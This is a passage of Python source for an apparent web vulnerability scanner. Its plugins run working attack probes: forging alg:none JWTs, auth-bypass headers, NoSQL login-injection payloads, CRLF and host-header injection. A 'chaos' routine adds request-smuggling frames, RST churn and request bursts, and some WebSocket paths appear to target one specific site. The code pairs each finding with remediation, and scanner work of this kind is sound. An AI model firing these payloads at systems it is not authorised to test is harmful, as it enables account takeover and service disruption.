                if marker.lower() in k.lower() or any(marker.lower() in v.lower() for v in vals):
                    ctx.emit("HIGH", ctx.base + qs,
                             f"CRLF injection via '{param}'",
                             f"injected header reflected: {k}",
                             "Reject CR/LF in redirect URL parameters.", ms)
                    return
            locs = h.get("location", [])
            if any(marker.lower() in lv.lower() for lv in locs):
                ctx.emit("HIGH", ctx.base + qs,
                         f"CRLF injection via '{param}' (in Location)",
                         f"Location={locs[0]}",
                         "Reject CR/LF in redirect URL parameters.", ms)
                return
        ctx.emit("PASS", ctx.target_url, "No CRLF injection detected", "tested 6 params", "", 0.0)


class HostHeaderInjectionPlugin(ExploitPlugin):
    name = "host_header"
    description = "Host-header reflection / cache poisoning / reset-poisoning check"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        evil = "aio-hostprobe.invalid"
        st, h, b, ms, _err = await ctx.req("GET", probe, extra_headers={"X-Forwarded-Host": evil, "X-Forwarded-Server": evil, "X-Host": evil})
        if st is None:
            ctx.emit("INFO", ctx.target_url, "Host-header probe did not reach target", "", "", 0.0)
            return
        text = b.decode("utf-8", errors="replace").lower()
        if evil.lower() in text:
            ctx.emit("HIGH", ctx.base + probe,
                     "Host-header reflection in response body",
                     f"reflected '{evil}' HTTP={st}",
                     "Do not derive links/redirects from Host or X-Forwarded-Host.", ms)
            return
        for k in h:
            if evil.lower() in k.lower() or any(evil.lower() in v.lower() for v in h[k]):
                ctx.emit("HIGH", ctx.base + probe,
                         "Host-header reflection in response headers",
                         f"header={k}", "Do not reflect untrusted host values.", ms)
                return
        locs = h.get("location", [])
        if any(evil.lower() in lv.lower() for lv in locs):
            ctx.emit("HIGH", ctx.base + probe,
                     "Host-header reflection in Location",
                     f"Location={locs[0]}", "Use absolute configured host, not header value.", ms)
            return
        ctx.emit("PASS", ctx.target_url, "No host-header reflection", "X-Forwarded-Host/X-Host tested", "", 0.0)


class JwtAlgNonePlugin(ExploitPlugin):
    name = "jwt_alg_none"
    description = "JWT 'alg:none' acceptance check (on discovered or configured Bearer tokens)"
    category = "exploit"

    @staticmethod
    def _b64u_decode(s: str) -> bytes:
        pad = "=" * (-len(s) % 4)
        return base64.urlsafe_b64decode(s + pad)

    @staticmethod
    def _b64u_encode(b: bytes) -> str:
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        st, h, _b, _ms, _err = await ctx.req("GET", probe)
        token = None
        cfg_bearer = str(ctx.cfg.get("bearer_token") or "").strip()
        if cfg_bearer:
            token = cfg_bearer.split(" ", 1)[1].strip() if cfg_bearer.lower().startswith("bearer ") else cfg_bearer
        if not token:
            for v in h.get("authorization", []):
                if v.lower().startswith("bearer "):
                    token = v.split(" ", 1)[1].strip()
                    break
        if not token:
            for c in h.get("set-cookie", []):
                m = re.search(r"(eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*)", c)
                if m:
                    token = m.group(1)
                    break
        if not token:
            ctx.emit("INFO", ctx.target_url, "No JWT discovered; skipping alg:none check",
                     "searched Authorization, Set-Cookie, and --bearer-token", "", 0.0)
            return
        parts = token.split(".")
        if len(parts) != 3:
            ctx.emit("INFO", ctx.target_url, "Discovered token is not a JWT", f"parts={len(parts)}", "", 0.0)
            return
        try:
            header = json.loads(self._b64u_decode(parts[0]))
            payload = json.loads(self._b64u_decode(parts[1]))
        except Exception as exc:
            ctx.emit("INFO", ctx.target_url, "JWT parse error", f"{type(exc).__name__}", "", 0.0)
            return
        orig_alg = header.get("alg", "")
        header2 = dict(header)
        header2["alg"] = "none"
        forged = f"{self._b64u_encode(json.dumps(header2, separators=(',', ':')).encode())}." \
                 f"{self._b64u_encode(json.dumps(payload, separators=(',', ':')).encode())}."
        st2, _h2, _b2, ms2, _e2 = await ctx.req(
            "GET", probe, extra_headers={"Authorization": f"Bearer {forged}"}
        )
        if st2 is not None and st2 < 400:
            ctx.emit("CRITICAL", ctx.base + probe,
                     f"JWT 'alg:none' accepted (was alg={orig_alg})",
                     f"HTTP={st2} with unsigned token",
                     "Reject 'none' algorithm explicitly in JWT verifier; pin allowed algorithms.", ms2)
            return
        for c in h.get("set-cookie", []):
            m = re.match(r"^([^=]+)=", c)
            if m and ("token" in m.group(1).lower() or "jwt" in m.group(1).lower()):
                cookie_name = m.group(1)
                st3, _h3, _b3, ms3, _e3 = await ctx.req(
                    "GET", probe, extra_headers={"Cookie": f"{cookie_name}={forged}"}
                )
                if st3 is not None and st3 < 400:
                    ctx.emit("CRITICAL", ctx.base + probe,
                             f"JWT 'alg:none' accepted via cookie '{cookie_name}'",
                             f"HTTP={st3} with unsigned token",
                             "Reject 'none' algorithm explicitly; pin allowed algorithms.", ms3)
                    return
        ctx.emit("PASS", ctx.target_url, "JWT alg:none rejected",
                 f"orig_alg={orig_alg}", "", 0.0)


class AuthBypassHeadersPlugin(ExploitPlugin):
    name = "auth_bypass_headers"
    description = "Header-based auth bypass verification on protected path"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        prot = ctx.cfg.get("protected_path", "/api/admin") or "/api/admin"
        base_st, _bh, _bb, _bm, _be = await ctx.req("GET", prot)
        if base_st is None:
            ctx.emit("INFO", ctx.target_url, "Protected path unreachable", f"path={prot}", "", 0.0)
            return
        if base_st not in (401, 403):
            ctx.emit("PASS", ctx.target_url, f"Protected path '{prot}' is not 401/403 (base={base_st})",
                     "verify auth is required", "", 0.0)
            return
        bypass_headers = [
            {"X-Forwarded-For": "127.0.0.1"},
            {"X-Forwarded-For": "127.0.0.1, 127.0.0.1"},
            {"X-Real-IP": "127.0.0.1"},
            {"X-Forwarded-Host": "localhost"},
            {"X-Original-URL": "/"},
            {"X-Rewrite-URL": "/"},
            {"X-Original-URL": prot},
            {"X-Custom-IP-Authorization": "127.0.0.1"},
            {"X-Forwarded-Prefix": "/"},
            {"X-HTTP-Method-Override": "GET"},
            {"Referer": "https://internal/admin"},
            {"X-Remote-Addr": "127.0.0.1"},
        ]
        for hdrs in bypass_headers:
            st, _h, b, ms, _err = await ctx.req("GET", prot, extra_headers=hdrs)
            if st is not None and st < 400 and st != base_st:
                ctx.emit("CRITICAL", ctx.base + prot,
                         f"Auth bypass via header {next(iter(hdrs.keys()))}",
                         f"base={base_st} bypass={st} bytes={len(b)}",
                         "Do not trust client-supplied forwarding/override headers; enforce auth server-side.", ms)
                return
        ctx.emit("PASS", ctx.target_url, f"Header-based auth bypass blocked on '{prot}'",
                 f"tested {len(bypass_headers)} header variants", "", 0.0)


class NosqlInjectionPlugin(ExploitPlugin):
    name = "nosql_injection"
    description = "NoSQL operator injection (Mongo-style $ne/$gt) in login-like endpoints"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        for probe in ("/api/login", "/api/auth", "/login", "/api/v1/login", "/api/session", "/api/auth/login"):
            payload_ops = (
                {"username": {"$ne": None}, "password": {"$ne": None}},
                {"email": {"$gt": ""}, "password": {"$gt": ""}},
                {"username": {"$regex": "^.*"}, "password": {"$regex": "^.*"}},
            )
            for op in payload_ops:
                body = json.dumps(op).encode("utf-8")
                st, _h, b, ms, _err = await ctx.req(
                    "POST", probe, body=body,
                    extra_headers={"Content-Type": "application/json", "Content-Length": str(len(body))},
                    max_body=8192,
                )
                if st is None:
                    continue
                text = b.decode("utf-8", errors="replace").lower()
                if st in (200, 201) and any(m in text for m in ("token", "session", "welcome", "dashboard", "success", "\"user\"")):
                    ctx.emit("CRITICAL", ctx.base + probe,
                             "NoSQL operator injection accepted on login endpoint",
                             f"HTTP={st} body_excerpt={text[:120]!r}",
                             "Type-check query parameters; never pass raw JSON to Mongo query.", ms)
                    return
        ctx.emit("PASS", ctx.target_url, "No NoSQL operator injection detected",
                 "tested $ne/$gt/$regex payloads", "", 0.0)


class GraphqlIntrospectionPlugin(ExploitPlugin):
    name = "graphql_introspection"
    description = "GraphQL introspection check against common GraphQL paths"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        query = json.dumps({"query": "{__schema{types{name kind}}}"}).encode("utf-8")
        for probe in ("/graphql", "/api/graphql", "/query", "/v1/graphql", "/api/v1/graphql", "/gql"):
            st, _h, b, ms, _err = await ctx.req(
                "POST", probe, body=query,
                extra_headers={"Content-Type": "application/json", "Content-Length": str(len(query))},
                max_body=65536,
            )
            if st is None:
                continue
            try:
                data = json.loads(b.decode("utf-8", errors="replace"))
            except Exception:
                continue
            types = (data.get("data") or {}).get("__schema", {}).get("types") or []
            if types:
                names = sorted({t.get("name", "") for t in types if t.get("name")} - {"__Schema", "__Type", "__Field"})[:15]
                ctx.emit("MEDIUM", ctx.base + probe,
                         "GraphQL introspection enabled",
                         f"HTTP={st} types_leaked={names}",
                         "Disable introspection in production or restrict to authenticated admins.", ms)
                return
        ctx.emit("PASS", ctx.target_url, "GraphQL introspection disabled or unreachable",
                 "tested 6 common paths", "", 0.0)


class CorsMisconfigPlugin(ExploitPlugin):
    name = "cors_misconfig"
    description = "CORS wildcard/origin-reflection verification"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        evil = "https://aio-cors.invalid"
        st, h, _b, ms, err = await ctx.req("GET", probe, extra_headers={"Origin": evil})
        if st is None:
            ctx.emit("INFO", ctx.target_url, "CORS probe did not reach target", f"{err}", "", 0.0)
            return
        acao = (h.get("access-control-allow-origin") or [""])[0]
        acac = (h.get("access-control-allow-credentials") or [""])[0].lower()
        if acao == evil or (acao == "*" and acac == "true"):
            sev = "CRITICAL" if acac == "true" else "HIGH"
            ctx.emit(sev, ctx.base + probe,
                     "Permissive CORS policy",
                     f"ACAO={acao} ACAC={acac or 'false'}",
                     "Replace dynamic origin reflection with an exact-match allowlist.", ms)
            return
        ctx.emit("PASS", ctx.target_url, "CORS policy not exploitable", f"ACAO={acao or 'absent'}", "", 0.0)


class WeakCookiesPlugin(ExploitPlugin):
    name = "weak_cookies"
    description = "Cookie flag verification (HttpOnly, Secure, SameSite) accounting for XSRF-TOKEN design"
    category = "exploit"

    async def run(self, ctx: PluginContext) -> None:
        probe = ctx.cfg.get("probe_path", "/") or "/"
        st, h, _b, ms, _err = await ctx.req("GET", probe)
        if st is None:
            ctx.emit("INFO", ctx.target_url, "Cookie probe did not reach target", "", "", 0.0)
            return
        cookies = h.get("set-cookie", [])
        if not cookies:
            ctx.emit("INFO", ctx.target_url, "No cookies set on probe path", f"path={probe}", "", 0.0)
            return
        weak = []
        for c in cookies:
            name = c.split("=", 1)[0].strip()
            low = c.lower()
            issues = []
            # Double-submit CSRF cookies (XSRF-TOKEN) must be readable by SPA JS; session cookies must have HttpOnly
            if "httponly" not in low and name.upper() != "XSRF-TOKEN":
                issues.append("noHttpOnly")
            if "samesite" not in low:
                issues.append("noSameSite")
            if ctx.use_tls and "secure" not in low:
                issues.append("noSecure")
            if issues:
                weak.append(f"{name}({','.join(issues)})")
        if weak:
            ctx.emit("MEDIUM", ctx.base + probe,
                     f"Weak cookie flags: {', '.join(weak[:6])}",
                     f"total={len(cookies)} weak={len(weak)}",
                     "Set HttpOnly (for session cookies), Secure, and SameSite on cookies.", ms)
            return
        ctx.emit("PASS", ctx.target_url, f"All {len(cookies)} cookies have hardened flags", "", "", 0.0)


class WebsocketAuthPlugin(ExploitPlugin):
    name = "websocket_auth"
    description = "WebSocket upgrade without auth token check across WS game/event paths"
    category = "exploit"

    WS_PATHS = ("/", "/chest-battles", "/crash", "/slide")

    async def run(self, ctx: PluginContext) -> None:
        for ws_path in self.WS_PATHS:
            try:
                wctx = ssl.create_default_context() if ctx.use_tls else None
                wr, ww = await asyncio.wait_for(
                    asyncio.open_connection(ctx.host, ctx.port, ssl=wctx, server_hostname=ctx.host if ctx.use_tls else None),
                    timeout=ctx.timeout,
                )
            except Exception as exc:
                ctx.emit("INFO", ctx.target_url, f"WebSocket probe ({ws_path}) did not reach target",
                         f"{type(exc).__name__}", "", 0.0)
                return
            try:
                wkey = base64.b64encode(os.urandom(16)).decode("ascii")
                ww.write(
                    (f"GET {ws_path} HTTP/1.1\r\nHost: {ctx.host_hdr}\r\nUpgrade: websocket\r\n"
                     f"Connection: Upgrade\r\nSec-WebSocket-Key: {wkey}\r\n"
                     f"Sec-WebSocket-Version: 13\r\nOrigin: https://aio-ws-probe.invalid\r\n\r\n").encode("ascii")
                )
                await asyncio.wait_for(ww.drain(), timeout=ctx.timeout)
                raw = await asyncio.wait_for(wr.read(512), timeout=ctx.timeout)
                first = raw.decode("latin1", errors="replace").splitlines()[0] if raw else ""
                if " 101 " in first:
                    scheme = "wss" if ctx.use_tls else "ws"
                    ctx.emit("HIGH", f"{scheme}://{ctx.host_hdr}{ws_path}",
                             "WebSocket upgrade accepted without auth token / untrusted Origin",
                             f"HTTP 101 {first!r}",
                             "Require session/token auth and Origin allowlist before upgrade.", 0.0)
                    return
            finally:
                try:
                    ww.close()
                    await ww.wait_closed()
                except Exception:
                    pass
        ctx.emit("PASS", ctx.target_url, "WebSocket upgrade rejected without credentials",
                 f"tested paths={list(self.WS_PATHS)}", "", 0.0)


def _register_builtin_plugins() -> None:
    for cls in (
        CfEdgePosturePlugin, SessionBootstrapPlugin, EndpointInventoryPlugin,
        XssReflectionPlugin, OpenRedirectPlugin, PathTraversalPlugin,
        SqliPlugin, CmdiPlugin, SstiPlugin, SsrfPlugin, XxePlugin,
        CrlfInjectionPlugin, HostHeaderInjectionPlugin, JwtAlgNonePlugin,
        AuthBypassHeadersPlugin, NosqlInjectionPlugin, GraphqlIntrospectionPlugin,
        CorsMisconfigPlugin, WeakCookiesPlugin, WebsocketAuthPlugin,
    ):
        PLUGIN_REGISTRY.register(cls(), source="builtin")


_register_builtin_plugins()


# ============================================================================
# Core utilities
# ============================================================================

class AsyncCircuitBreaker:
    def __init__(self, failure_threshold: int = 3, recovery_timeout_sec: float = 5.0) -> None:
        self.failure_threshold = max(1, failure_threshold)
        self.recovery_timeout_sec = max(0.5, recovery_timeout_sec)
        self.state = "CLOSED"
        self.consecutive_failures = 0
        self.opened_at = 0.0
        self.half_open_inflight = False

    def allow_request(self) -> bool:
        if self.state == "CLOSED":
            return True
        if self.state == "OPEN":
            if (time.monotonic() - self.opened_at) >= self.recovery_timeout_sec:
                self.state = "HALF_OPEN"
                self.half_open_inflight = True
                return True
            return False
        if not self.half_open_inflight:
            self.half_open_inflight = True
            return True
        return False

    def record_success(self) -> None:
        self.consecutive_failures = 0
        self.half_open_inflight = False
        self.state = "CLOSED"

    def record_failure(self) -> None:
        self.consecutive_failures += 1
        self.half_open_inflight = False
        if self.state == "HALF_OPEN" or self.consecutive_failures >= self.failure_threshold:
            self.state = "OPEN"
            self.opened_at = time.monotonic()


class HotReloadRegistry:
    def __init__(self, files: Sequence[str], primaries: Sequence[str], fallbacks: Sequence[str]) -> None:
        self.files = [Path(f) for f in files]
        self.primaries = [u for u in (self._norm(x) for x in primaries) if u]
        self.fallbacks = [u for u in (self._norm(x) for x in fallbacks) if u]
        self._mtimes: Dict[str, float] = {}
        self._dirty = False
        self.reload_count = 0
        self.nodes: List[EndpointNode] = []
        self.breakers: Dict[str, AsyncCircuitBreaker] = {}
        self.sync(force=True)

    @staticmethod
    def _norm(raw: str) -> Optional[str]:
        s = raw.strip()
        if not s or s.startswith("#"):
            return None
        if re.match(r"^[a-z][a-z0-9+.-]*://", s, re.IGNORECASE):
            if s.split("://", 1)[0].lower() not in ("http", "https"):
                return None
        else:
            s = f"https://{s}"
        parsed = urllib.parse.urlparse(s)
        if not parsed.hostname:
            return None
        return urllib.parse.urlunparse(parsed)

    def mark_dirty(self) -> None:
        self._dirty = True

    def _parse_file(self, path: Path) -> List[EndpointNode]:
        out: List[EndpointNode] = []
        if not path.exists():
            return out
        try:
            raw = path.read_text(encoding="utf-8", errors="replace")
        except OSError as exc:
            print(f"[hot-reload] {path}: {exc}", file=sys.stderr)
            return out
        if path.suffix.lower() == ".json":
            try:
                data = json.loads(raw)
            except json.JSONDecodeError as exc:
                print(f"[hot-reload] {path}: invalid JSON ({exc})", file=sys.stderr)
                return out
            rows = data if isinstance(data, list) else data.get("targets") or data.get("endpoints") or data.get("urls") or []
            for row in rows:
                if isinstance(row, str):
                    u = self._norm(row)
                    if u:
                        out.append(EndpointNode(u, 5, "primary", str(path)))
                elif isinstance(row, dict):
                    u = self._norm(str(row.get("url") or row.get("endpoint") or row.get("target") or row.get("host") or ""))
                    if not u:
                        continue
                    try:
                        pr = int(row.get("priority", row.get("weight", 5)))
                    except (TypeError, ValueError):
                        pr = 5
                    tier = "fallback" if str(row.get("tier", "")).lower() in ("fallback", "backup", "secondary") else "primary"
                    out.append(EndpointNode(u, pr, tier, str(path)))
        else:
            for line in raw.splitlines():
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = [tok.strip() for tok in re.split(r"[,\s]+", line) if tok.strip()]
                u = self._norm(parts[0])
                if not u:
                    continue
                pr = 5
                tier = "primary"
                for tok in parts[1:]:
                    if tok.lower() in ("fallback", "backup", "secondary"):
                        tier = "fallback"
                    else:
                        try:
                            pr = int(tok)
                        except ValueError:
                            pass
                out.append(EndpointNode(u, pr, tier, str(path)))
        return out

    def is_dirty(self) -> bool:
        if self._dirty:
            return True
        for f in self.files:
            try:
                if f.exists() and self._mtimes.get(str(f)) != f.stat().st_mtime:
                    return True
            except OSError:
                continue
        return False

    def sync(self, force: bool = False) -> Tuple[bool, int]:
        if not force and not self.is_dirty():
            return False, len(self.nodes)
        collected: List[EndpointNode] = []
        for idx, u in enumerate(self.primaries, start=1):
            collected.append(EndpointNode(u, idx, "primary", "cli:primary"))
        for idx, u in enumerate(self.fallbacks, start=1):
            collected.append(EndpointNode(u, 100 + idx, "fallback", "cli:fallback"))
        for f in self.files:
            if f.exists():
                try:
                    self._mtimes[str(f)] = f.stat().st_mtime
                except OSError:
                    pass
                collected.extend(self._parse_file(f))
        best: Dict[str, EndpointNode] = {}
        for n in collected:
            prev = best.get(n.url)
            if prev is None or (n.tier == "primary" and prev.tier != "primary") or n.priority < prev.priority:
                best[n.url] = n
        self.nodes = sorted(best.values(), key=lambda x: (0 if x.tier == "primary" else 1, x.priority, x.url))
        for n in self.nodes:
            if n.url not in self.breakers:
                self.breakers[n.url] = AsyncCircuitBreaker()
        self._dirty = False
        self.reload_count += 1
        return True, len(self.nodes)


def utc_now() -> str:
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def is_cf_ip(ip_str: str) -> bool:
    try:
        ip_o = ipaddress.ip_address(ip_str)
        return ip_o.version == 4 and any(ip_o in net for net in CLOUDFLARE_IPV4_CIDRS)
    except ValueError:
        return False


def is_non_public_ip(ip_str: str) -> bool:
    try:
        ip_o = ipaddress.ip_address(ip_str)
        return ip_o.is_private or ip_o.is_loopback or ip_o.is_link_local or ip_o.is_reserved or ip_o.is_multicast
    except ValueError:
        return False


def format_host_header(host: str, port: Optional[int] = None) -> str:
    if not host:
        return ""
    literal = f"[{host}]" if ":" in host else host
    if port and port not in (80, 443):
        return f"{literal}:{port}"
    return literal


def load_wordlist(wordlist_path: str) -> List[str]:
    if not wordlist_path:
        return []
    p = Path(wordlist_path)
    if not p.exists():
        return []
    try:
        text = p.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        print(f"[wordlist] {wordlist_path}: {exc}", file=sys.stderr)
        return []
    words: List[str] = []
    for line in text.splitlines():
        w = line.strip().lower().strip(".")
        if w and not w.startswith("#") and re.match(r"^[a-z0-9-]+$", w):
            words.append(w)
    return words


def query_crtsh_sync(root_domain: str, timeout: float = 8.0) -> Set[str]:
    discovered: Set[str] = set()
    q = urllib.parse.quote(f"%.{root_domain}")
    url = f"https://crt.sh/?q={q}&output=json"
    req = urllib.request.Request(url, headers={"User-Agent": DEFAULT_BROWSER_UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read(2_000_000).decode("utf-8", errors="replace")
            data = json.loads(raw)
            if isinstance(data, list):
                for item in data:
                    for candidate_raw in str(item.get("name_value", "")).splitlines():
                        cand = candidate_raw.strip().lower().lstrip("*.")
                        if cand == root_domain or cand.endswith("." + root_domain):
                            if re.match(r"^[a-z0-9.-]+$", cand):
                                discovered.add(cand)
    except Exception:
        pass
    return discovered


async def async_raw_http(
    connect_host: str, port: int, use_tls: bool, sni_host: str, host_header: str,
    method: str = "GET", path_qs: str = "/",
    extra_headers: Optional[Dict[str, str]] = None, body: Optional[bytes] = None,
    timeout: float = 5.0, max_body: int = 131072,
) -> Tuple[Optional[int], Dict[str, List[str]], bytes, float, Optional[str]]:
    t0 = time.perf_counter()
    ssl_ctx: Optional[ssl.SSLContext] = None
    sni_arg: Optional[str] = None
    if use_tls:
        ssl_ctx = ssl.create_default_context()
        sni_usable = False
        if sni_host:
            try:
                ipaddress.ip_address(sni_host)
                sni_usable = False
            except ValueError:
                sni_usable = True
        if not sni_usable:
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE
            sni_arg = ""
        else:
            sni_arg = sni_host
            if sni_host != connect_host:
                ssl_ctx.check_hostname = False
                ssl_ctx.verify_mode = ssl.CERT_NONE
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(connect_host, port, ssl=ssl_ctx, server_hostname=sni_arg),
            timeout=timeout,
        )
    except Exception as exc:
        return None, {}, b"", (time.perf_counter() - t0) * 1000.0, f"Connect:{type(exc).__name__}"

    hdrs: Dict[str, str] = {
        "Host": host_header,
        "User-Agent": DEFAULT_BROWSER_UA,
        "Connection": "close",
    }
    if extra_headers:
        hdrs.update(extra_headers)
    if body is not None and "content-length" not in {k.lower() for k in hdrs}:
        hdrs["Content-Length"] = str(len(body))

    wire = ("\r\n".join([f"{method.upper()} {path_qs} HTTP/1.1"] + [f"{k}: {v}" for k, v in hdrs.items()]) + "\r\n\r\n").encode("latin1")
    if body:
        wire += body

    try:
        writer.write(wire)
        await asyncio.wait_for(writer.drain(), timeout=timeout)
        buf = bytearray()
        while len(buf) < max_body + 32768:
            chunk = await asyncio.wait_for(reader.read(8192), timeout=timeout)
            if not chunk:
                break
            buf.extend(chunk)
            sep_idx = buf.find(b"\r\n\r\n")
            if sep_idx != -1 and (len(buf) - sep_idx - 4) >= max_body:
                break
        dt = (time.perf_counter() - t0) * 1000.0
        sep = buf.find(b"\r\n\r\n")
        if sep == -1:
            return None, {}, b"", dt, "MalformedHeaders"
        head_str = buf[:sep].decode("latin1", errors="replace")
        body_bytes = bytes(buf[sep + 4: sep + 4 + max_body])
        lines = head_str.splitlines()
        code: Optional[int] = None
        if lines:
            m = re.match(r"^HTTP/\d(?:\.\d)?\s+(\d{3})", lines[0].strip())
            if m:
                code = int(m.group(1))
        resp_hdrs: Dict[str, List[str]] = {}
        for hline in lines[1:]:
            if ":" in hline:
                k, v = hline.split(":", 1)
                resp_hdrs.setdefault(k.strip().lower(), []).append(v.strip())
        return code, resp_hdrs, body_bytes, dt, None
    except asyncio.TimeoutError:
        return None, {}, b"", (time.perf_counter() - t0) * 1000.0, "Timeout"
    except Exception as exc:
        return None, {}, b"", (time.perf_counter() - t0) * 1000.0, f"IO:{type(exc).__name__}"
    finally:
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass


def emit_finding(
    findings: List[Finding], on_finding: Optional[Callable[[Finding], None]],
    severity: str, module: str, target: str, title: str,
    evidence: str, remediation: str, elapsed_ms: float,
) -> None:
    item = Finding(
        severity=severity, module=module, target=target, title=title,
        evidence=evidence, remediation=remediation, elapsed_ms=round(elapsed_ms, 2),
    )
    findings.append(item)
    if on_finding:
        on_finding(item)


# ============================================================================
# Plugin runner
# ============================================================================

async def run_plugins(
    registry: PluginRegistry,
    enabled: Optional[Set[str]],
    target_url: str,
    findings: List[Finding],
    on_finding: Optional[Callable[[Finding], None]] = None,
    cfg: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    parsed = urllib.parse.urlparse(target_url)
    if not parsed.scheme or not parsed.hostname:
        emit_finding(findings, on_finding, "HIGH", "PLUGIN", target_url,
                     "Invalid --target-url", target_url, "Provide valid http(s) URL.", 0.0)
        return {"ran": 0, "total": 0}
    host = parsed.hostname
    use_tls = parsed.scheme.lower() == "https"
    port = parsed.port or (443 if use_tls else 80)
    host_hdr = format_host_header(host, port)
    base = f"{parsed.scheme}://{host_hdr}"
    cfg = cfg or {}
    shared_session_headers = build_app_headers(cfg)

    plugins_to_run = registry.enabled_list(enabled)
    ran = 0
    for plugin in plugins_to_run:
        ctx = PluginContext(
            target_url=target_url, host=host, port=port, use_tls=use_tls,
            host_hdr=host_hdr, base=base,
            timeout=float(cfg.get("timeout", 5.0)),
            stall_sec=float(cfg.get("stall_sec", 2.0)),
            plugin_name=plugin.name.upper(), findings=findings,
            on_finding=on_finding, cfg=cfg,
            session_headers=shared_session_headers,
        )
        try:
            await plugin.run(ctx)
            ran += 1
        except Exception as exc:
            emit_finding(findings, on_finding, "MEDIUM", plugin.name.upper(), target_url,
                         f"Plugin error: {type(exc).__name__}: {exc}", "",
                         "Fix plugin implementation.", 0.0)
    return {"ran": ran, "total": len(plugins_to_run)}


# ============================================================================
# Chaos suite (framing, slow body, RST, burst)
# ============================================================================

async def run_chaos_suite(
    target_url: str, probe_path: str,
    stall_sec: float, rst_count: int, burst_count: int,
    burst_concurrency: int, timeout: float,
    findings: List[Finding], on_finding: Optional[Callable[[Finding], None]] = None,
    app_headers: Optional[Dict[str, str]] = None,
) -> None:
    parsed = urllib.parse.urlparse(target_url)
    if not parsed.scheme or not parsed.hostname:
        return
    host = parsed.hostname
    use_tls = parsed.scheme.lower() == "https"
    port = parsed.port or (443 if use_tls else 80)
    host_hdr = format_host_header(host, port)
    clean_probe = "/" + probe_path.lstrip("/")
    probe_url = urllib.parse.urljoin(f"{parsed.scheme}://{host_hdr}/", clean_probe.lstrip("/"))

    ssl_ctx = ssl.create_default_context() if use_tls else None
    t0 = time.perf_counter()
    framing_out: List[str] = []
    raw_frames = (
        f"POST {clean_probe} HTTP/1.1\r\nHost: {host_hdr}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n".encode("ascii"),
        f"GET {clean_probe} HTTP/1.1\r\nHost: {host_hdr}\r\nX-AIO-Pad: {'A' * 32768}\r\nConnection: close\r\n\r\n".encode("ascii"),
    )
    for rf in raw_frames:
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(host, port, ssl=ssl_ctx, server_hostname=host if use_tls else None),
                timeout=4.0,
            )
            try:
                w.write(rf)
                await asyncio.wait_for(w.drain(), timeout=4.0)
                resp = await asyncio.wait_for(r.read(1024), timeout=4.0)
                framing_out.append(resp.decode("latin1", errors="replace").splitlines()[0] if resp else "EOF")
            finally:
                w.close()
                await w.wait_closed()
        except Exception as exc:
            framing_out.append(f"ERR:{type(exc).__name__}")
    has_200 = any(" 200 " in x for x in framing_out)
    all_errors = all(x.startswith("ERR:") for x in framing_out) if framing_out else False
    if has_200:
        sev, title, rem = "HIGH", "HTTP CL/TE framing & oversized header fracture", "Reject conflicting CL/TE headers and enforce header size limits."
    elif all_errors:
        sev, title, rem = "INFO", "Framing probes could not reach the application", "Verify endpoint reachability and TLS handshake."
    else:
        sev, title, rem = "PASS", "HTTP CL/TE framing & oversized header fracture", ""
    emit_finding(findings, on_finding, sev, "FRACTURE", probe_url, title,
                 f"responses={framing_out}", rem, (time.perf_counter() - t0) * 1000.0)

    t0 = time.perf_counter()
    try:
        r, w = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=ssl_ctx, server_hostname=host if use_tls else None),
            timeout=4.0,
        )
        try:
            w.write(f"POST {clean_probe} HTTP/1.1\r\nHost: {host_hdr}\r\nContent-Type: application/json\r\nContent-Length: 512\r\nConnection: close\r\n\r\n{{\"stall\":".encode("ascii"))
            await asyncio.wait_for(w.drain(), timeout=4.0)
            await asyncio.sleep(stall_sec)
            try:
                w.write(b"1}")
                await asyncio.wait_for(w.drain(), timeout=3.0)
                await asyncio.wait_for(r.read(512), timeout=3.0)
            except Exception:
                pass
        finally:
            w.close()
            await w.wait_closed()
    except Exception:
        pass
    emit_finding(findings, on_finding, "INFO", "FRACTURE", probe_url,
                 f"Slow-body stall ({stall_sec}s) completed", "", "", (time.perf_counter() - t0) * 1000.0)

    t0 = time.perf_counter()
    rst_sent = 0
    for _ in range(max(0, rst_count)):
        try:
            s = socket.create_connection((host, port), timeout=1.5)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
            s.close()
            rst_sent += 1
        except Exception:
            pass
    emit_finding(findings, on_finding, "INFO", "FRACTURE", probe_url,
                 f"RST churn ({rst_sent}/{rst_count})", "", "", (time.perf_counter() - t0) * 1000.0)

    if burst_count > 0:
        sem = asyncio.Semaphore(max(1, burst_concurrency))
        lats: List[float] = []
        hist: Dict[str, int] = {}

        async def _bw() -> None:
            async with sem:
                c, _h, _b, d_ms, e_s = await async_raw_http(
                    host, port, use_tls, host, host_hdr, "GET", clean_probe,
                    extra_headers=app_headers, timeout=timeout, max_body=4096,
                )
                k = str(c) if c is not None else (e_s or "ERR")
                hist[k] = hist.get(k, 0) + 1
                if c is not None:
                    lats.append(d_ms)

        t0 = time.perf_counter()
        await asyncio.gather(*[_bw() for _ in range(burst_count)])
        b_dt = (time.perf_counter() - t0) * 1000.0
        p95 = round(sorted(lats)[min(len(lats) - 1, max(0, math.ceil(0.95 * len(lats)) - 1))], 2) if lats else -1.0
        err_5xx = sum(v for k, v in hist.items() if k.isdigit() and int(k) >= 500)
